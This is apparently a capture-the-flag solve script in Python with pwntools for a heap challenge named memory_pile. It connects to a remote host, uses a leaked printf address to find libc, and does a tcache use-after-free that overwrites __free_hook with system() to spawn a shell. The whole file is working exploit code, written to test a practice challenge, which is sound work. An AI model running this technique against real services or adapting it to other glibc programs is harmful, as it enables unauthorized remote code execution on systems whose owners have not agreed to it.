#!/usr/bin/env python3

#solve script by eth007, for testing the chall

from pwn import *

elf = ELF("./memory_pile")
libc = ELF("./libc-2.27.so")

#conn = elf.process()
conn = remote("143.244.152.111", 42006)

conn.recvuntil("0x")
leak = int(conn.recvline(), 16)
libc.address = leak - libc.symbols["printf"]

log.info("printf(): " + hex(leak))
log.info("__free_hook: " + hex(libc.symbols["__free_hook"]))
log.info("system(): " + hex(libc.symbols["system"]))

def alloc(i):
  conn.sendlineafter("Choose wisely > ", "1")
  conn.sendlineafter("With great power comes great responsibility > ", str(i))

def fill(i, content):
  conn.sendlineafter("Choose wisely > ", "3")
  conn.sendlineafter("With great power comes great responsibility > ", str(i))
  conn.sendlineafter("Let me have it, boss > ", content)

def free(i):
  conn.sendlineafter("Choose wisely > ", "2")
  conn.sendlineafter("With great power comes great responsibility > ", str(i))

alloc(0)
fill(0, "/bin/sh")
alloc(1)
free(1)
fill(1, p64(libc.symbols["__free_hook"]))
alloc(2)
alloc(3)
fill(3, p64(libc.symbols["system"]))
free(0)
conn.interactive()
